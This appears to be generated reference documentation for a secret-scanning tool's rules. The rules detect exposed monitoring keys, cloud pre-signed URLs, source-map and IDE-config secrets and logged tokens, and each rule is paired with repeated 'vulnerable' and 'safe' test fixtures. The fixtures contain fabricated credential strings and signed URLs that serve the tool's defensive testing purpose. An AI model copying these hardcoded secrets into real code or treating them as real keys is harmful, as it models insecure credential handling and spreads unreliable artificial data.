**Vulnerable example** ([`src/lib/rules/fixtures/monitoring-keys.vulnerable.ts`](../src/lib/rules/fixtures/monitoring-keys.vulnerable.ts)):

```ts
// Positive fixtures for privileged monitoring, search, and analytics keys (#2994)

export const MONITORING_SERVER_SECRETS = {
  SENTRY_AUTH_TOKEN: "a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90",
  HONEYCOMB_API_KEY: "hc_server_99887766554433221100aabbccdd",
  ALGOLIA_ADMIN_KEY: "9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d",
  MIXPANEL_SERVICE_ACCOUNT_SECRET: "mp_svc_secret_value_9988776655443322",
  LAUNCHDARKLY_SDK_KEY: "sdk-11111111-2222-3333-4444-555555555555",
};
```

**Safe example** ([`src/lib/rules/fixtures/monitoring-keys.safe.ts`](../src/lib/rules/fixtures/monitoring-keys.safe.ts)):

```ts
// Negative fixtures: public client/browser keys for monitoring, search, and analytics (#2994)

export const MONITORING_CLIENT_CONFIG = {
  NEW_RELIC_BROWSER_KEY: "NRJS-a1b2c3d4e5f60718293",
  NEXT_PUBLIC_SENTRY_DSN: "https://a1b2c3d4e5f60718293a4b5c6d7e8f90@o12345.ingest.sentry.io/67890",
  HONEYCOMB_DATASET: "web-frontend-traces",
  NEXT_PUBLIC_MAPBOX_TOKEN: "pk.eyJ1IjoiZGVtb3VzZXIiLCJhIjoiY2wxMjM0NTY3In0.publicClientToken",
  NEXT_PUBLIC_ALGOLIA_SEARCH_KEY: "8f7e6d5c4b3a291807f6e5d4c3b2a190",
  MIXPANEL_PROJECT_TOKEN: "1234567890abcdef1234567890abcdef",
  LAUNCHDARKLY_MOBILE_KEY: "mob-11111111-2222-3333-4444-555555555555",
  NEXT_PUBLIC_POSTHOG_KEY: "phc_PublicIngestKey1234567890abcdef",
};
```

### SEC_MONITORING_SENTRY_AUTH_TOKEN

**Sentry Auth Token Exposed**

Detects Sentry org/user auth tokens (`sntrys_`, `sntryu_`, `SENTRY_AUTH_TOKEN`) while ignoring public Sentry DSNs.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** All Source & Config Files
- **Disable:** `disabledRules: ["SEC_MONITORING_SENTRY_AUTH_TOKEN"]` (family flag: `monitoringKeyRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/monitoring-keys.vulnerable.ts`](../src/lib/rules/fixtures/monitoring-keys.vulnerable.ts)):

```ts
// Positive fixtures for privileged monitoring, search, and analytics keys (#2994)

export const MONITORING_SERVER_SECRETS = {
  SENTRY_AUTH_TOKEN: "a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90",
  HONEYCOMB_API_KEY: "hc_server_99887766554433221100aabbccdd",
  ALGOLIA_ADMIN_KEY: "9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d",
  MIXPANEL_SERVICE_ACCOUNT_SECRET: "mp_svc_secret_value_9988776655443322",
  LAUNCHDARKLY_SDK_KEY: "sdk-11111111-2222-3333-4444-555555555555",
};
```

**Safe example** ([`src/lib/rules/fixtures/monitoring-keys.safe.ts`](../src/lib/rules/fixtures/monitoring-keys.safe.ts)):

```ts
// Negative fixtures: public client/browser keys for monitoring, search, and analytics (#2994)

export const MONITORING_CLIENT_CONFIG = {
  NEW_RELIC_BROWSER_KEY: "NRJS-a1b2c3d4e5f60718293",
  NEXT_PUBLIC_SENTRY_DSN: "https://a1b2c3d4e5f60718293a4b5c6d7e8f90@o12345.ingest.sentry.io/67890",
  HONEYCOMB_DATASET: "web-frontend-traces",
  NEXT_PUBLIC_MAPBOX_TOKEN: "pk.eyJ1IjoiZGVtb3VzZXIiLCJhIjoiY2wxMjM0NTY3In0.publicClientToken",
  NEXT_PUBLIC_ALGOLIA_SEARCH_KEY: "8f7e6d5c4b3a291807f6e5d4c3b2a190",
  MIXPANEL_PROJECT_TOKEN: "1234567890abcdef1234567890abcdef",
  LAUNCHDARKLY_MOBILE_KEY: "mob-11111111-2222-3333-4444-555555555555",
  NEXT_PUBLIC_POSTHOG_KEY: "phc_PublicIngestKey1234567890abcdef",
};
```

### SEC_MONITORING_HONEYCOMB_API_KEY

**Honeycomb API Key Exposed**

Detects Honeycomb API/admin keys (`hcaik_`, `hcmik_`, `HONEYCOMB_API_KEY`, `x-honeycomb-team`).

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** All Source & Config Files
- **Disable:** `disabledRules: ["SEC_MONITORING_HONEYCOMB_API_KEY"]` (family flag: `monitoringKeyRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/monitoring-keys.vulnerable.ts`](../src/lib/rules/fixtures/monitoring-keys.vulnerable.ts)):

```ts
// Positive fixtures for privileged monitoring, search, and analytics keys (#2994)

export const MONITORING_SERVER_SECRETS = {
  SENTRY_AUTH_TOKEN: "a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90",
  HONEYCOMB_API_KEY: "hc_server_99887766554433221100aabbccdd",
  ALGOLIA_ADMIN_KEY: "9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d",
  MIXPANEL_SERVICE_ACCOUNT_SECRET: "mp_svc_secret_value_9988776655443322",
  LAUNCHDARKLY_SDK_KEY: "sdk-11111111-2222-3333-4444-555555555555",
};
```

**Safe example** ([`src/lib/rules/fixtures/monitoring-keys.safe.ts`](../src/lib/rules/fixtures/monitoring-keys.safe.ts)):

```ts
// Negative fixtures: public client/browser keys for monitoring, search, and analytics (#2994)

export const MONITORING_CLIENT_CONFIG = {
  NEW_RELIC_BROWSER_KEY: "NRJS-a1b2c3d4e5f60718293",
  NEXT_PUBLIC_SENTRY_DSN: "https://a1b2c3d4e5f60718293a4b5c6d7e8f90@o12345.ingest.sentry.io/67890",
  HONEYCOMB_DATASET: "web-frontend-traces",
  NEXT_PUBLIC_MAPBOX_TOKEN: "pk.eyJ1IjoiZGVtb3VzZXIiLCJhIjoiY2wxMjM0NTY3In0.publicClientToken",
  NEXT_PUBLIC_ALGOLIA_SEARCH_KEY: "8f7e6d5c4b3a291807f6e5d4c3b2a190",
  MIXPANEL_PROJECT_TOKEN: "1234567890abcdef1234567890abcdef",
  LAUNCHDARKLY_MOBILE_KEY: "mob-11111111-2222-3333-4444-555555555555",
  NEXT_PUBLIC_POSTHOG_KEY: "phc_PublicIngestKey1234567890abcdef",
};
```

### SEC_MONITORING_MAPBOX_SECRET_TOKEN

**Mapbox Secret Access Token Exposed**

Detects privileged Mapbox `sk.*` tokens while ignoring public browser `pk.*` tokens.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** All Source & Config Files
- **Disable:** `disabledRules: ["SEC_MONITORING_MAPBOX_SECRET_TOKEN"]` (family flag: `monitoringKeyRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/monitoring-keys.vulnerable.ts`](../src/lib/rules/fixtures/monitoring-keys.vulnerable.ts)):

```ts
// Positive fixtures for privileged monitoring, search, and analytics keys (#2994)

export const MONITORING_SERVER_SECRETS = {
  SENTRY_AUTH_TOKEN: "a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90",
  HONEYCOMB_API_KEY: "hc_server_99887766554433221100aabbccdd",
  ALGOLIA_ADMIN_KEY: "9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d",
  MIXPANEL_SERVICE_ACCOUNT_SECRET: "mp_svc_secret_value_9988776655443322",
  LAUNCHDARKLY_SDK_KEY: "sdk-11111111-2222-3333-4444-555555555555",
};
```

**Safe example** ([`src/lib/rules/fixtures/monitoring-keys.safe.ts`](../src/lib/rules/fixtures/monitoring-keys.safe.ts)):

```ts
// Negative fixtures: public client/browser keys for monitoring, search, and analytics (#2994)

export const MONITORING_CLIENT_CONFIG = {
  NEW_RELIC_BROWSER_KEY: "NRJS-a1b2c3d4e5f60718293",
  NEXT_PUBLIC_SENTRY_DSN: "https://a1b2c3d4e5f60718293a4b5c6d7e8f90@o12345.ingest.sentry.io/67890",
  HONEYCOMB_DATASET: "web-frontend-traces",
  NEXT_PUBLIC_MAPBOX_TOKEN: "pk.eyJ1IjoiZGVtb3VzZXIiLCJhIjoiY2wxMjM0NTY3In0.publicClientToken",
  NEXT_PUBLIC_ALGOLIA_SEARCH_KEY: "8f7e6d5c4b3a291807f6e5d4c3b2a190",
  MIXPANEL_PROJECT_TOKEN: "1234567890abcdef1234567890abcdef",
  LAUNCHDARKLY_MOBILE_KEY: "mob-11111111-2222-3333-4444-555555555555",
  NEXT_PUBLIC_POSTHOG_KEY: "phc_PublicIngestKey1234567890abcdef",
};
```

### SEC_MONITORING_ALGOLIA_ADMIN_KEY

**Algolia Admin API Key Exposed**

Detects Algolia admin API keys while ignoring public search-only keys.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** All Source & Config Files
- **Disable:** `disabledRules: ["SEC_MONITORING_ALGOLIA_ADMIN_KEY"]` (family flag: `monitoringKeyRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/monitoring-keys.vulnerable.ts`](../src/lib/rules/fixtures/monitoring-keys.vulnerable.ts)):

```ts
// Positive fixtures for privileged monitoring, search, and analytics keys (#2994)

export const MONITORING_SERVER_SECRETS = {
  SENTRY_AUTH_TOKEN: "a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90",
  HONEYCOMB_API_KEY: "hc_server_99887766554433221100aabbccdd",
  ALGOLIA_ADMIN_KEY: "9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d",
  MIXPANEL_SERVICE_ACCOUNT_SECRET: "mp_svc_secret_value_9988776655443322",
  LAUNCHDARKLY_SDK_KEY: "sdk-11111111-2222-3333-4444-555555555555",
};
```

**Safe example** ([`src/lib/rules/fixtures/monitoring-keys.safe.ts`](../src/lib/rules/fixtures/monitoring-keys.safe.ts)):

```ts
// Negative fixtures: public client/browser keys for monitoring, search, and analytics (#2994)

export const MONITORING_CLIENT_CONFIG = {
  NEW_RELIC_BROWSER_KEY: "NRJS-a1b2c3d4e5f60718293",
  NEXT_PUBLIC_SENTRY_DSN: "https://a1b2c3d4e5f60718293a4b5c6d7e8f90@o12345.ingest.sentry.io/67890",
  HONEYCOMB_DATASET: "web-frontend-traces",
  NEXT_PUBLIC_MAPBOX_TOKEN: "pk.eyJ1IjoiZGVtb3VzZXIiLCJhIjoiY2wxMjM0NTY3In0.publicClientToken",
  NEXT_PUBLIC_ALGOLIA_SEARCH_KEY: "8f7e6d5c4b3a291807f6e5d4c3b2a190",
  MIXPANEL_PROJECT_TOKEN: "1234567890abcdef1234567890abcdef",
  LAUNCHDARKLY_MOBILE_KEY: "mob-11111111-2222-3333-4444-555555555555",
  NEXT_PUBLIC_POSTHOG_KEY: "phc_PublicIngestKey1234567890abcdef",
};
```

### SEC_MONITORING_MIXPANEL_SERVICE_SECRET

**Mixpanel Service Account Secret Exposed**

Detects Mixpanel service account and API secrets while ignoring public project tokens.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** All Source & Config Files
- **Disable:** `disabledRules: ["SEC_MONITORING_MIXPANEL_SERVICE_SECRET"]` (family flag: `monitoringKeyRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/monitoring-keys.vulnerable.ts`](../src/lib/rules/fixtures/monitoring-keys.vulnerable.ts)):

```ts
// Positive fixtures for privileged monitoring, search, and analytics keys (#2994)

export const MONITORING_SERVER_SECRETS = {
  SENTRY_AUTH_TOKEN: "a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90",
  HONEYCOMB_API_KEY: "hc_server_99887766554433221100aabbccdd",
  ALGOLIA_ADMIN_KEY: "9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d",
  MIXPANEL_SERVICE_ACCOUNT_SECRET: "mp_svc_secret_value_9988776655443322",
  LAUNCHDARKLY_SDK_KEY: "sdk-11111111-2222-3333-4444-555555555555",
};
```

**Safe example** ([`src/lib/rules/fixtures/monitoring-keys.safe.ts`](../src/lib/rules/fixtures/monitoring-keys.safe.ts)):

```ts
// Negative fixtures: public client/browser keys for monitoring, search, and analytics (#2994)

export const MONITORING_CLIENT_CONFIG = {
  NEW_RELIC_BROWSER_KEY: "NRJS-a1b2c3d4e5f60718293",
  NEXT_PUBLIC_SENTRY_DSN: "https://a1b2c3d4e5f60718293a4b5c6d7e8f90@o12345.ingest.sentry.io/67890",
  HONEYCOMB_DATASET: "web-frontend-traces",
  NEXT_PUBLIC_MAPBOX_TOKEN: "pk.eyJ1IjoiZGVtb3VzZXIiLCJhIjoiY2wxMjM0NTY3In0.publicClientToken",
  NEXT_PUBLIC_ALGOLIA_SEARCH_KEY: "8f7e6d5c4b3a291807f6e5d4c3b2a190",
  MIXPANEL_PROJECT_TOKEN: "1234567890abcdef1234567890abcdef",
  LAUNCHDARKLY_MOBILE_KEY: "mob-11111111-2222-3333-4444-555555555555",
  NEXT_PUBLIC_POSTHOG_KEY: "phc_PublicIngestKey1234567890abcdef",
};
```

### SEC_MONITORING_LAUNCHDARKLY_SDK_KEY

**LaunchDarkly Server SDK Key Exposed**

Detects LaunchDarkly `sdk-*` server SDK keys while ignoring `mob-*` mobile/client IDs.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** All Source & Config Files
- **Disable:** `disabledRules: ["SEC_MONITORING_LAUNCHDARKLY_SDK_KEY"]` (family flag: `monitoringKeyRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/monitoring-keys.vulnerable.ts`](../src/lib/rules/fixtures/monitoring-keys.vulnerable.ts)):

```ts
// Positive fixtures for privileged monitoring, search, and analytics keys (#2994)

export const MONITORING_SERVER_SECRETS = {
  SENTRY_AUTH_TOKEN: "a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90",
  HONEYCOMB_API_KEY: "hc_server_99887766554433221100aabbccdd",
  ALGOLIA_ADMIN_KEY: "9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d",
  MIXPANEL_SERVICE_ACCOUNT_SECRET: "mp_svc_secret_value_9988776655443322",
  LAUNCHDARKLY_SDK_KEY: "sdk-11111111-2222-3333-4444-555555555555",
};
```

**Safe example** ([`src/lib/rules/fixtures/monitoring-keys.safe.ts`](../src/lib/rules/fixtures/monitoring-keys.safe.ts)):

```ts
// Negative fixtures: public client/browser keys for monitoring, search, and analytics (#2994)

export const MONITORING_CLIENT_CONFIG = {
  NEW_RELIC_BROWSER_KEY: "NRJS-a1b2c3d4e5f60718293",
  NEXT_PUBLIC_SENTRY_DSN: "https://a1b2c3d4e5f60718293a4b5c6d7e8f90@o12345.ingest.sentry.io/67890",
  HONEYCOMB_DATASET: "web-frontend-traces",
  NEXT_PUBLIC_MAPBOX_TOKEN: "pk.eyJ1IjoiZGVtb3VzZXIiLCJhIjoiY2wxMjM0NTY3In0.publicClientToken",
  NEXT_PUBLIC_ALGOLIA_SEARCH_KEY: "8f7e6d5c4b3a291807f6e5d4c3b2a190",
  MIXPANEL_PROJECT_TOKEN: "1234567890abcdef1234567890abcdef",
  LAUNCHDARKLY_MOBILE_KEY: "mob-11111111-2222-3333-4444-555555555555",
  NEXT_PUBLIC_POSTHOG_KEY: "phc_PublicIngestKey1234567890abcdef",
};
```

### SEC_MONITORING_POSTHOG_PERSONAL_KEY

**PostHog Personal API Key Exposed**

Detects PostHog `phx_*` personal API keys while ignoring public `phc_*` project ingestion keys.

- **CWE:** `CWE-798`
- **Severity:** `CRITICAL`
- **Languages:** All Source & Config Files
- **Disable:** `disabledRules: ["SEC_MONITORING_POSTHOG_PERSONAL_KEY"]` (family flag: `monitoringKeyRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/monitoring-keys.vulnerable.ts`](../src/lib/rules/fixtures/monitoring-keys.vulnerable.ts)):

```ts
// Positive fixtures for privileged monitoring, search, and analytics keys (#2994)

export const MONITORING_SERVER_SECRETS = {
  SENTRY_AUTH_TOKEN: "a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90",
  HONEYCOMB_API_KEY: "hc_server_99887766554433221100aabbccdd",
  ALGOLIA_ADMIN_KEY: "9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d",
  MIXPANEL_SERVICE_ACCOUNT_SECRET: "mp_svc_secret_value_9988776655443322",
  LAUNCHDARKLY_SDK_KEY: "sdk-11111111-2222-3333-4444-555555555555",
};
```

**Safe example** ([`src/lib/rules/fixtures/monitoring-keys.safe.ts`](../src/lib/rules/fixtures/monitoring-keys.safe.ts)):

```ts
// Negative fixtures: public client/browser keys for monitoring, search, and analytics (#2994)

export const MONITORING_CLIENT_CONFIG = {
  NEW_RELIC_BROWSER_KEY: "NRJS-a1b2c3d4e5f60718293",
  NEXT_PUBLIC_SENTRY_DSN: "https://a1b2c3d4e5f60718293a4b5c6d7e8f90@o12345.ingest.sentry.io/67890",
  HONEYCOMB_DATASET: "web-frontend-traces",
  NEXT_PUBLIC_MAPBOX_TOKEN: "pk.eyJ1IjoiZGVtb3VzZXIiLCJhIjoiY2wxMjM0NTY3In0.publicClientToken",
  NEXT_PUBLIC_ALGOLIA_SEARCH_KEY: "8f7e6d5c4b3a291807f6e5d4c3b2a190",
  MIXPANEL_PROJECT_TOKEN: "1234567890abcdef1234567890abcdef",
  LAUNCHDARKLY_MOBILE_KEY: "mob-11111111-2222-3333-4444-555555555555",
  NEXT_PUBLIC_POSTHOG_KEY: "phc_PublicIngestKey1234567890abcdef",
};
```

### SEC_AWS_PRESIGNED_URL

**Committed AWS Pre-Signed Storage URL**

Detects committed AWS S3 pre-signed URLs (`X-Amz-Signature` / `AWSAccessKeyId`), adjusting severity based on `X-Amz-Date` + `X-Amz-Expires` and masking signatures.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** All Source & Config Files
- **Disable:** `disabledRules: ["SEC_AWS_PRESIGNED_URL"]` (family flag: `presignedUrlRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/presigned-url-cloud.vulnerable.ts`](../src/lib/rules/fixtures/presigned-url-cloud.vulnerable.ts)):

```ts
// Positive fixtures for AWS, GCP, and Azure pre-signed URLs & SAS tokens (#2995)

export const AWS_LONG_LIVED_URL =
  "https://my-bucket.s3.us-east-1.amazonaws.com/backups/db.sql?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Credential=AKIAEXAMPLERUN000000/20261201/us-east-1/s3/aws4_request&X-Amz-Date=20261201T000000Z&X-Amz-Expires=2592000&X-Amz-SignedHeaders=host&X-Amz-Signature=9f8e7d6c5b4a39281726354433221100fedcba9876543210";

export const GCP_NON_EXPIRING_OR_LONG_URL =
  "https://storage.googleapis.com/private-assets/keys.tar.gz?X-Goog-Algorithm=GOOG4-RSA-SHA256&X-Goog-Credential=svc@proj.iam.gserviceaccount.com/20261201/auto/storage/goog4_request&X-Goog-Date=20261201T000000Z&X-Goog-Expires=1209600&X-Goog-SignedHeaders=host&X-Goog-Signature=4a5b6c7d8e9f00112233445566778899aabbccddeeff00112233";

export const AZURE_SAS_URL =
  "https://contoso.blob.core.windows.net/exports/users.csv?sv=2022-11-02&ss=b&srt=co&sp=rwdlac&se=2030-01-01T00:00:00Z&st=2026-12-01T00:00:00Z&spr=https&sig=AzUrEsAsSiGnAtUrE987654321AbCdEfGhIjKlMnOpQr%3D";
```

**Safe example** ([`src/lib/rules/fixtures/presigned-url-cloud.safe.ts`](../src/lib/rules/fixtures/presigned-url-cloud.safe.ts)):

```ts
// Negative fixtures: ordinary URLs with unrelated `sig` query params and placeholder URLs (#2995)

export const WEBHOOK_CALLBACK_URL =
  "https://example.com/webhooks/verify?event=invoice.paid&sig=deadbeefcafebabe12345678&ts=1735000000";

export const CDN_ASSET_URL =
  "https://cdn.example.org/images/logo.png?version=2026&sig=99aabbccddeeff001122";

export const PLACEHOLDER_AWS_URL =
  "https://bucket.s3.amazonaws.com/file.txt?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Expires=900&X-Amz-Signature=YOUR_SIGNATURE_PLACEHOLDER";
```

### SEC_GCP_SIGNED_URL

**Committed Google Cloud Signed URL**

Detects committed Google Cloud Storage signed URLs (`X-Goog-Signature` or `GoogleAccessId`), parsing expiry and masking cryptographic signatures.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** All Source & Config Files
- **Disable:** `disabledRules: ["SEC_GCP_SIGNED_URL"]` (family flag: `presignedUrlRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/presigned-url-cloud.vulnerable.ts`](../src/lib/rules/fixtures/presigned-url-cloud.vulnerable.ts)):

```ts
// Positive fixtures for AWS, GCP, and Azure pre-signed URLs & SAS tokens (#2995)

export const AWS_LONG_LIVED_URL =
  "https://my-bucket.s3.us-east-1.amazonaws.com/backups/db.sql?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Credential=AKIAEXAMPLERUN000000/20261201/us-east-1/s3/aws4_request&X-Amz-Date=20261201T000000Z&X-Amz-Expires=2592000&X-Amz-SignedHeaders=host&X-Amz-Signature=9f8e7d6c5b4a39281726354433221100fedcba9876543210";

export const GCP_NON_EXPIRING_OR_LONG_URL =
  "https://storage.googleapis.com/private-assets/keys.tar.gz?X-Goog-Algorithm=GOOG4-RSA-SHA256&X-Goog-Credential=svc@proj.iam.gserviceaccount.com/20261201/auto/storage/goog4_request&X-Goog-Date=20261201T000000Z&X-Goog-Expires=1209600&X-Goog-SignedHeaders=host&X-Goog-Signature=4a5b6c7d8e9f00112233445566778899aabbccddeeff00112233";

export const AZURE_SAS_URL =
  "https://contoso.blob.core.windows.net/exports/users.csv?sv=2022-11-02&ss=b&srt=co&sp=rwdlac&se=2030-01-01T00:00:00Z&st=2026-12-01T00:00:00Z&spr=https&sig=AzUrEsAsSiGnAtUrE987654321AbCdEfGhIjKlMnOpQr%3D";
```

**Safe example** ([`src/lib/rules/fixtures/presigned-url-cloud.safe.ts`](../src/lib/rules/fixtures/presigned-url-cloud.safe.ts)):

```ts
// Negative fixtures: ordinary URLs with unrelated `sig` query params and placeholder URLs (#2995)

export const WEBHOOK_CALLBACK_URL =
  "https://example.com/webhooks/verify?event=invoice.paid&sig=deadbeefcafebabe12345678&ts=1735000000";

export const CDN_ASSET_URL =
  "https://cdn.example.org/images/logo.png?version=2026&sig=99aabbccddeeff001122";

export const PLACEHOLDER_AWS_URL =
  "https://bucket.s3.amazonaws.com/file.txt?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Expires=900&X-Amz-Signature=YOUR_SIGNATURE_PLACEHOLDER";
```

### SEC_AZURE_SAS_TOKEN

**Committed Azure Shared Access Signature (SAS)**

Detects Azure SAS tokens (`sig=`, `sv=`, `se=`), avoiding false positives on unrelated `?sig=` query params and calibrating severity by `se=` expiration.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** All Source & Config Files
- **Disable:** `disabledRules: ["SEC_AZURE_SAS_TOKEN"]` (family flag: `presignedUrlRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/presigned-url-cloud.vulnerable.ts`](../src/lib/rules/fixtures/presigned-url-cloud.vulnerable.ts)):

```ts
// Positive fixtures for AWS, GCP, and Azure pre-signed URLs & SAS tokens (#2995)

export const AWS_LONG_LIVED_URL =
  "https://my-bucket.s3.us-east-1.amazonaws.com/backups/db.sql?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Credential=AKIAEXAMPLERUN000000/20261201/us-east-1/s3/aws4_request&X-Amz-Date=20261201T000000Z&X-Amz-Expires=2592000&X-Amz-SignedHeaders=host&X-Amz-Signature=9f8e7d6c5b4a39281726354433221100fedcba9876543210";

export const GCP_NON_EXPIRING_OR_LONG_URL =
  "https://storage.googleapis.com/private-assets/keys.tar.gz?X-Goog-Algorithm=GOOG4-RSA-SHA256&X-Goog-Credential=svc@proj.iam.gserviceaccount.com/20261201/auto/storage/goog4_request&X-Goog-Date=20261201T000000Z&X-Goog-Expires=1209600&X-Goog-SignedHeaders=host&X-Goog-Signature=4a5b6c7d8e9f00112233445566778899aabbccddeeff00112233";

export const AZURE_SAS_URL =
  "https://contoso.blob.core.windows.net/exports/users.csv?sv=2022-11-02&ss=b&srt=co&sp=rwdlac&se=2030-01-01T00:00:00Z&st=2026-12-01T00:00:00Z&spr=https&sig=AzUrEsAsSiGnAtUrE987654321AbCdEfGhIjKlMnOpQr%3D";
```

**Safe example** ([`src/lib/rules/fixtures/presigned-url-cloud.safe.ts`](../src/lib/rules/fixtures/presigned-url-cloud.safe.ts)):

```ts
// Negative fixtures: ordinary URLs with unrelated `sig` query params and placeholder URLs (#2995)

export const WEBHOOK_CALLBACK_URL =
  "https://example.com/webhooks/verify?event=invoice.paid&sig=deadbeefcafebabe12345678&ts=1735000000";

export const CDN_ASSET_URL =
  "https://cdn.example.org/images/logo.png?version=2026&sig=99aabbccddeeff001122";

export const PLACEHOLDER_AWS_URL =
  "https://bucket.s3.amazonaws.com/file.txt?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Expires=900&X-Amz-Signature=YOUR_SIGNATURE_PLACEHOLDER";
```

### SEC_SOURCEMAP_SOURCES_CONTENT_SECRET

**Secret Embedded in Source Map sourcesContent**

Detects secrets embedded inside `sourcesContent` of committed `.map` files in build output and reports the original source file path.

- **CWE:** `CWE-312`
- **Severity:** `HIGH`
- **Languages:** Source Maps (*.map)
- **Disable:** `disabledRules: ["SEC_SOURCEMAP_SOURCES_CONTENT_SECRET"]` (family flag: `sourceMapRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/sourcemap-rules.test.ts`](../src/lib/rules/sourcemap-rules.test.ts)):

```json
{
  "version": 3,
  "sources": ["src/config/payments.ts"],
  "sourcesContent": ["export const SECRET = 'Bearer prod-token-abc1234567890';"]
}
```

**Safe example** ([`src/lib/rules/sourcemap-rules.test.ts`](../src/lib/rules/sourcemap-rules.test.ts)):

```json
{
  "version": 3,
  "sources": ["src/index.ts"],
  "mappings": "AAAA"
}
```

### SEC_SOURCEMAP_SOURCES_CONTENT_DISCLOSURE

**Source Code Embedded in Committed Source Map**

Low-severity notice when committed `.map` build files embed `sourcesContent` containing original source code and comments.

- **CWE:** `CWE-540`
- **Severity:** `LOW`
- **Languages:** Source Maps (*.map)
- **Disable:** `disabledRules: ["SEC_SOURCEMAP_SOURCES_CONTENT_DISCLOSURE"]` (family flag: `sourceMapRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/sourcemap-rules.test.ts`](../src/lib/rules/sourcemap-rules.test.ts)):

```json
{
  "version": 3,
  "sources": ["src/index.ts"],
  "sourcesContent": ["export const ok = true;"]
}
```

**Safe example** ([`src/lib/rules/sourcemap-rules.test.ts`](../src/lib/rules/sourcemap-rules.test.ts)):

```json
{
  "version": 3,
  "sources": ["src/index.ts"],
  "mappings": "AAAA"
}
```

### SEC_SOURCEMAP_NO_SOURCES_CONTENT

**Committed Source Map Without sourcesContent**

Low-severity notice when committed `.map` files exist without `sourcesContent`.

- **CWE:** `CWE-540`
- **Severity:** `LOW`
- **Languages:** Source Maps (*.map)
- **Disable:** `disabledRules: ["SEC_SOURCEMAP_NO_SOURCES_CONTENT"]` (family flag: `sourceMapRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/sourcemap-rules.test.ts`](../src/lib/rules/sourcemap-rules.test.ts)):

```json
{
  "version": 3,
  "sources": ["src/index.ts"],
  "mappings": "AAAA"
}
```

**Safe example** ([`src/lib/rules/sourcemap-rules.test.ts`](../src/lib/rules/sourcemap-rules.test.ts)):

```text
# Exclude build source maps from Git
*.map
dist/
```

### SEC_IDE_CONFIG_SECRET

**Hardcoded Credential in IDE Launch or Run Configuration**

Detects hardcoded secrets inside `env`, `envFile`, and argument values of `.vscode/launch.json` (with JSONC comment support), `.vscode/settings.json`, and `.idea` run configuration XML files, reporting the configuration name.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** VS Code (.vscode/launch.json, .vscode/settings.json), JetBrains (.idea XML)
- **Disable:** `disabledRules: ["SEC_IDE_CONFIG_SECRET"]` (family flag: `ideConfigRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/ide-config-rules.test.ts`](../src/lib/rules/ide-config-rules.test.ts)):

```json
{
  "configurations": [
    {
      "name": "Launch API",
      "env": { "API_SIGNING_SECRET": "Bearer prod-session-secret-token-9f8e7d6c" }
    }
  ]
}
```

**Safe example** ([`src/lib/rules/ide-config-rules.test.ts`](../src/lib/rules/ide-config-rules.test.ts)):

```json
{
  "configurations": [
    {
      "name": "Launch API",
      "envFile": "${workspaceFolder}/.env.local"
    }
  ]
}
```

### SEC_LOG_SECRET_EXPOSURE

**Secret, Header, Cookie, or Connection String Exposed in Committed Log**

Scans committed `*.log`, `npm-debug.log`, and `yarn-error.log` files (sampling oversized logs with a skipped notice) for tokens, Authorization headers, cookies, and database connection strings, recommending `.gitignore` exclusions.

- **CWE:** `CWE-532`
- **Severity:** `HIGH`
- **Languages:** Log & Debug Output (*.log, npm-debug.log, yarn-error.log)
- **Disable:** `disabledRules: ["SEC_LOG_SECRET_EXPOSURE"]` (family flag: `logFileRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/log-file-rules.test.ts`](../src/lib/rules/log-file-rules.test.ts)):

```text
Authorization: Bearer super_secret_prod_bearer_token_987654321
```

